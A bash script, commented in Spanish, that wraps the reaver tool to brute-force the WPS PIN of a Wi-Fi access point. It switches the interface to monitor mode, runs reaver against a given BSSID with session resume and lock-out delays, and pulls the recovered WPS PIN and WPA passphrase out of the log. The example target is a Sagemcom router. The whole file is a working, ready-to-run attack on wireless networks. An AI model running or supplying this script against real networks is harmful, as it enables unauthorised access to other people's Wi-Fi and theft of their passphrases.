#!/usr/bin/env bash
# wps_reaver_loop.sh — wrapper de reaver (t6x v1.6.x) con sesión persistente.
#
# Reemplaza al script ad-hoc que generó wps_reaver_loop.log (13 intentos
# fijos con -p 12345670, sin sesión, sin -f/-F/-d/-l, mezclando dos BSSIDs).
#
# NO reinventa el bucle PIN: reaver ya lo gestiona internamente con:
#   -s <file>     sesión persistente (.wpc); auto-restaura sin repetir PINs
#   -d <s>        delay entre intentos PIN
#   -l <s>        delay si el AP locks (rate-limiting)
#   -g <n>        tope de intentos PIN
#   -f            fixed (no channel hopping; ya con -c pero refuerza)
#   -F            ignore FCS (RT3070 añade FCS; sin esto reaver descarta)
#
# El wrapper solo: fija canal con iw, lanza reaver con esos flags, vigila
# el fichero de cancelación, y acota con timeout global.
#
# Uso (dentro de WSL uifipill-wps, iface NO necesita estar en monitor:
# el script la pone):
#   wps_reaver_loop.sh <BSSID> <CHANNEL> [IFACE] [SESSION_FILE]
#
# Ejemplo:
#   wps_reaver_loop.sh 44:d4:54:bc:de:f6 1 wlan0 /root/.reaver/sagemcom.wpc
#
# Entorno (override):
#   PIN_DELAY     delay entre PINs (default 1)
#   LOCK_DELAY    delay si AP locks (default 65; el AP bloquea ~60s)
#   MAX_PINS      tope de PINs (default 100)
#   GLOBAL_TIMEOUT  segundos tope global (default 3600)
#
# Salida: /mnt/c/Users/Public/wps_reaver_loop_<bssid>.log

set -u

BSSID="${1:?uso: $0 <BSSID> <CHANNEL> [IFACE] [SESSION_FILE]}"
CHANNEL="${2:?uso: $0 <BSSID> <CHANNEL> [IFACE] [SESSION_FILE]}"
IFACE="${3:-wlan0}"
SESSION_FILE="${4:-/root/.reaver/reaver_$(echo "$BSSID" | tr ':' '_').wpc}"

PIN_DELAY="${PIN_DELAY:-1}"
LOCK_DELAY="${LOCK_DELAY:-65}"
MAX_PINS="${MAX_PINS:-100}"
GLOBAL_TIMEOUT="${GLOBAL_TIMEOUT:-3600}"

# Fichero de cancelación standalone (la app Tauri usa wps_temp_paths() con
# PID; este script standalone usa un path fijo). touch este fichero para abortar.
CANCEL="/tmp/uifipill_reaver_cancel.flag"
LOG="/mnt/c/Users/Public/wps_reaver_loop_$(echo "$BSSID" | tr ':' '_').log"

log() { echo "[$(date -u '+%Y-%m-%dT%H:%M:%SZ')] $*" | tee -a "$LOG"; }

log "=== START bssid=$BSSID channel=$CHANNEL iface=$IFACE session=$SESSION_FILE ==="
log "params: PIN_DELAY=${PIN_DELAY}s LOCK_DELAY=${LOCK_DELAY}s MAX_PINS=${MAX_PINS} GLOBAL_TIMEOUT=${GLOBAL_TIMEOUT}s"

if [ ! -d "/sys/class/net/$IFACE" ]; then
  log "ERROR: iface $IFACE no existe."
  exit 2
fi

# Monitor mode (secuencia down/addr/monitor/up del proyecto, SET_MONITOR_MAC)
ip link set "$IFACE" down 2>/dev/null
ip link set "$IFACE" address "$(cat /sys/class/net/$IFACE/address 2>/dev/null)" 2>/dev/null
iw dev "$IFACE" set type monitor 2>/dev/null
ip link set "$IFACE" up
# Fijar canal (reaver -c lo pide pero el fdrv AIC a veces no lo aplica)
iw dev "$IFACE" set channel "$CHANNEL" 2>/dev/null

# Asegurar dir de sesión
mkdir -p "$(dirname "$SESSION_FILE")" 2>/dev/null

# Lanzar reaver en background con los flags nativos.
# -s: sesión persistente; al reanudar (misma invocación con mismo -s)
#     reaver continúa desde el último PIN probado SIN repetir.
# -f: fixed channel (no hopping).
# -F: ignore FCS (RT3070).
# -d: delay entre PINs.
# -l: delay si AP locks.
# -g: tope de PINs.
# -vv: verbose.
timeout "$GLOBAL_TIMEOUT" reaver -i "$IFACE" -b "$BSSID" -c "$CHANNEL" -f -F \
  -d "$PIN_DELAY" -l "$LOCK_DELAY" -g "$MAX_PINS" \
  -s "$SESSION_FILE" -vv >> "$LOG" 2>&1 &
RPID=$!

log "reaver PID=$RPID lanzado (timeout ${GLOBAL_TIMEOUT}s)."

# Vigilar cancelación mientras reaver corre
while kill -0 "$RPID" 2>/dev/null; do
  if [ -f "$CANCEL" ]; then
    log "Cancelado por $CANCEL. Matando reaver."
    kill "$RPID" 2>/dev/null
    rm -f "$CANCEL"
    break
  fi
  sleep 1
done

wait "$RPID" 2>/dev/null
RC=$?

log "=== END rc=$RC ==="

# Reaver deja la sesión en $SESSION_FILE; re-ejecutar este script con el
# mismo -s continúa desde el último PIN probado.
if grep -qiE 'WPS PIN:|WPA PSK:' "$LOG"; then
  log "ÉXITO — extraer del log:"
  grep -iE 'WPS PIN:|WPA PSK:' "$LOG" | tail -5
fi
